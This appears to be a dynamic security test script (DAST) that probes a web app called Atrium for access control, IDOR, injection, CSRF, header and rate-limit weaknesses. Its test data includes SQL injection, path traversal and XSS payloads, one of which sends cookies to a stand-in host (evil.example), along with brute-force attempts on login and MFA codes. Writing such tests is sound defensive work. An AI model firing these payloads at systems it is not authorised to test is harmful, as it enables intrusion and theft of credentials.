#!/usr/bin/env node
/**
 * Dynamic security probe (DAST) for Atrium. Authorised testing of our own deployment only.
 *   BASE=https://<your-app>.vercel.app DEMO_PASSWORD=... node scripts/dast-probe.mjs
 * Uses only the synthetic probe account (probe.test, S24009999). On first run it enrolls that
 * account's MFA and keeps the secret in .data/probe-secret.json (git-ignored).
 */
import fs from "node:fs";
import { Client } from "./lib/client.mjs";

const BASE = process.env.BASE ?? "http://localhost:3000";
const PW = process.env.DEMO_PASSWORD ?? "password";
const SECRET_FILE = ".data/probe-secret.json";
const rnd = () => Math.random().toString(36).slice(2, 8);
const results = [];
const probe = (id, what, pass, observed) => { results.push({ id, what, pass, observed }); console.log(`${pass ? "PASS" : "FAIL"}  ${id}  ${what}\n      ${observed}`); };

const PROTECTED = ["/api/me", "/api/students/F23000412/record", "/api/advisees", "/api/advising", "/api/corrections/mine", "/api/corrections/queue", "/api/assignments", "/api/audit/events", "/api/audit/alerts", "/api/audit/hunt", "/api/audit/stats", "/api/ops/faults", "/api/users"];
const STAFF = ["/api/advisees", "/api/corrections/mine", "/api/corrections/queue", "/api/assignments", "/api/audit/events", "/api/audit/alerts", "/api/audit/hunt", "/api/audit/stats", "/api/ops/faults", "/api/users"];

const anon = new Client(BASE);
// P01
{
  const codes = [];
  for (const p of PROTECTED) codes.push((await anon.req(p)).status);
  probe("P01", `anonymous calls to ${PROTECTED.length} protected routes`, codes.every((c) => c === 401), `statuses: ${[...new Set(codes)].join(",")}`);
}

// Sign in as the synthetic probe student.
const stu = new Client(BASE);
const saved = fs.existsSync(SECRET_FILE) ? JSON.parse(fs.readFileSync(SECRET_FILE, "utf8")) : {};
const login = await stu.login("probe.test", PW, saved[BASE]);
if (login.secret && !saved[BASE]) { saved[BASE] = login.secret; fs.mkdirSync(".data", { recursive: true }); fs.writeFileSync(SECRET_FILE, JSON.stringify(saved), { mode: 0o600 }); }
if (!login.ok) { console.error("Could not sign in as probe.test:", login.r?.status, login.r?.json); process.exit(2); }

// P02
{
  const codes = [];
  for (const p of STAFF) codes.push((await stu.req(p)).status);
  probe("P02", `student session on ${STAFF.length} staff-only routes`, codes.every((c) => c === 403), `statuses: ${[...new Set(codes)].join(",")}`);
}
// P03
{
  const ids = ["F23000412", "S24000587", "F23000633", "S24000719", "F23000845", "S24000162", "F23000978", "S24000294", "F23000351", "F23000506", "S24000823", "F23000267", "F23009999", "S24000000", "S24009999%00", "f23000412"];
  let leaks = 0; const st = new Set();
  for (const id of ids) { const r = await stu.req(`/api/students/${id}/record`); st.add(r.status); if (r.status === 200 && !id.startsWith("S24009999")) leaks++; if (/enrollments|grade"/.test(r.text) && !id.startsWith("S24009999")) leaks++; }
  probe("P03", `${ids.length} cross-student record requests (IDOR, CWE-639)`, leaks === 0, `leaks: ${leaks}, statuses: ${[...st].join(",")}`);
}
// P04
{
  const payloads = ["' OR '1'='1", "1; DROP TABLE records.students;--", "../../etc/passwd", "${7*7}", "{{7*7}}", "%00", "F23000412' UNION SELECT password_hash FROM idp.accounts--", "<img src=x onerror=alert(1)>", "\u0000\u0001", "A".repeat(3000)];
  let bad = 0; const st = new Set();
  for (const p of payloads) {
    for (const r of [await stu.req(`/api/students/${encodeURIComponent(p)}/record`), await stu.req("/api/advising", { method: "POST", body: { topic: p.slice(0, 80), message: `probe ${p}`.slice(0, 1000) } })]) {
      st.add(r.status);
      if (r.status >= 500 || (p.length > 4 && r.text.includes(p)) || /stack|node_modules|SELECT|syntax error/i.test(r.text)) bad++;
    }
  }
  probe("P04", `${payloads.length * 2} injection and fuzz requests`, bad === 0, `server errors or reflections: ${bad}, statuses: ${[...st].join(",")}`);
}
// P05
{
  const r = await stu.req("/api/advising", { method: "POST", body: { topic: "Hello", message: "<script>document.location='https://evil.example/?c='+document.cookie</script>" } });
  probe("P05", "stored XSS payload in an advising message", r.status === 422 && !r.text.includes("<script"), `status ${r.status}, content-type ${r.headers.get("content-type")}`);
}
// P06
{
  const st = [];
  for (const m of ["PUT", "DELETE", "PATCH"]) for (const p of ["/api/students/S24009999/record", "/api/audit/events", "/api/me"]) st.push((await stu.req(p, { method: m, body: {} })).status);
  probe("P06", "PUT, DELETE and PATCH on read-only routes", st.every((s) => s === 405), `statuses: ${[...new Set(st)].join(",")}`);
}
// P07
{
  const page = await anon.req("/login");
  const api = await stu.req("/api/me");
  const h = page.headers;
  const want = { "content-security-policy": /nonce-.+strict-dynamic.*frame-ancestors 'none'/, "strict-transport-security": /max-age=\d{7,}/, "x-content-type-options": /nosniff/, "x-frame-options": /DENY/, "referrer-policy": /strict-origin/ };
  const missing = Object.entries(want).filter(([k, re]) => !re.test(h.get(k) ?? "")).map(([k]) => k);
  const fresh = new Client(BASE);
  const lr = await fresh.req("/api/auth/login", { method: "POST", body: { username: "probe.test", password: PW } });
  const sc = (lr.headers.getSetCookie?.() ?? []).join(" | ");
  const flags = /HttpOnly/i.test(sc) && /Secure/i.test(sc) && /SameSite=Strict/i.test(sc) && /__Host-/.test(sc);
  const noServer = !h.get("x-powered-by");
  probe("P07", "security headers, cookie flags, no framework banner", missing.length === 0 && flags && noServer && api.headers.get("cache-control") === "no-store", `missing headers: ${missing.join(",") || "none"}; cookie flags ok: ${flags}; x-powered-by absent: ${noServer}`);
}
// P08
{
  const bodies = ["{", "[]", "null", '{"topic": 1, "message": []}', '{"topic":"a","message":"b","isAdmin":true}'];
  const st = []; let leak = 0;
  for (const b of bodies) { const r = await stu.req("/api/advising", { method: "POST", body: b, raw: true, headers: { "content-type": "application/json" } }); st.push(r.status); if (/at |Error:|stack/.test(r.text)) leak++; }
  probe("P08", "malformed and mass-assignment JSON bodies", st.every((s) => s === 422) && leak === 0, `statuses: ${st.join(",")}`);
}
// P09
{
  const a = await anon.req("/api/idp/authenticate", { method: "POST", body: { username: "syeda.advisor", password: PW } });
  const b = await anon.req("/api/idp/control", { method: "POST", body: { mode: "outage", by: "probe" } });
  const c = await anon.req("/api/idp/reset-mfa", { method: "POST", body: { subject: "ADV201" }, headers: { "x-idp-client": "guess" } });
  probe("P09", "direct calls to the identity provider without client or control secret", [a.status, b.status, c.status].every((s) => s === 401), `statuses: ${a.status},${b.status},${c.status}`);
}
// P10
{
  const u = `nobody.${rnd()}`; const c = new Client(BASE); const st = [];
  for (let i = 0; i < 7; i++) st.push((await c.req("/api/auth/login", { method: "POST", body: { username: u, password: "wrong" } })).status);
  probe("P10", "seven wrong-password logins for one username", st.slice(0, 5).every((s) => s === 401) && st.slice(5).every((s) => s === 429), `statuses: ${st.join(",")}`);
}
// P11
{
  const a = await stu.req("/api/advising", { method: "POST", body: { topic: "CSRF test", message: "This should be blocked by CSRF." }, csrf: false });
  const b = await stu.req("/api/advising", { method: "POST", body: { topic: "CSRF test", message: "This should be blocked by CSRF." }, headers: { origin: "https://evil.example" } });
  probe("P11", "cross-site write without the CSRF header or from a foreign Origin", a.status === 403 && b.status === 403, `statuses: ${a.status},${b.status}`);
}
// P12
{
  const c = new Client(BASE);
  await c.req("/api/auth/login", { method: "POST", body: { username: "probe.test", password: PW } });
  const st = [];
  for (let i = 0; i < 7; i++) st.push((await c.req("/api/auth/mfa", { method: "POST", body: { code: String(100000 + i) } })).status);
  probe("P12", "guessing the 6-digit second factor", st.slice(0, 5).every((s) => s === 401) && st.slice(5).some((s) => s === 429 || s === 401) && !st.includes(200), `statuses: ${st.join(",")}`);
}

const passed = results.filter((r) => r.pass).length;
console.log(`\n${passed}/${results.length} probes passed against ${BASE} at ${new Date().toISOString()}`);
await stu.req("/api/auth/logout", { method: "POST" });
process.exit(passed === results.length ? 0 : 1);
